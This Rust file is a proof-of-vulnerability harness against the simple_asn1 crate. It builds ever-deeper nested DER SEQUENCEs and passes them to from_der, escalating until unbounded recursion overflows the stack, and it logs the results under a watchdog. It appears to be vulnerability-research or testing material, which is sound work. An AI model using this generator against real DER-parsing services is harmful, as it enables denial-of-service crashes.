// PoV: simple_asn1 / nest — n nested DER SEQUENCEs (30 <len> ...) around INTEGER 0; from_der recurses into constructed values with no depth limit
// Amplifier: n nested DER SEQUENCEs (30 <len> ...) around INTEGER 0; from_der recurses into constructed values with no depth limit
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-nest        # escalate

fn generate(n: u64) -> Vec<u8> {
    use std::collections::VecDeque;
    fn der_len(len: usize) -> Vec<u8> {
        if len < 0x80 {
            vec![len as u8]
        } else {
            let be = len.to_be_bytes();
            let first = be.iter().position(|&b| b != 0).unwrap();
            let sig = &be[first..];
            let mut out = Vec::with_capacity(sig.len() + 1);
            out.push(0x80 | sig.len() as u8);
            out.extend_from_slice(sig);
            out
        }
    }
    let mut buf: VecDeque<u8> = VecDeque::from(vec![0x02, 0x01, 0x00]);
    for _ in 0..n {
        let child_len = buf.len();
        for &b in der_len(child_len).iter().rev() {
            buf.push_front(b);
        }
        buf.push_front(0x30);
    }
    buf.make_contiguous();
    Vec::from(buf)
}

fn consume(data: &[u8]) -> Result<(), String> {
    match simple_asn1::from_der(data) {
        Ok(_blocks) => Ok(()),
        Err(e) => Err(format!("{e:?}")),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
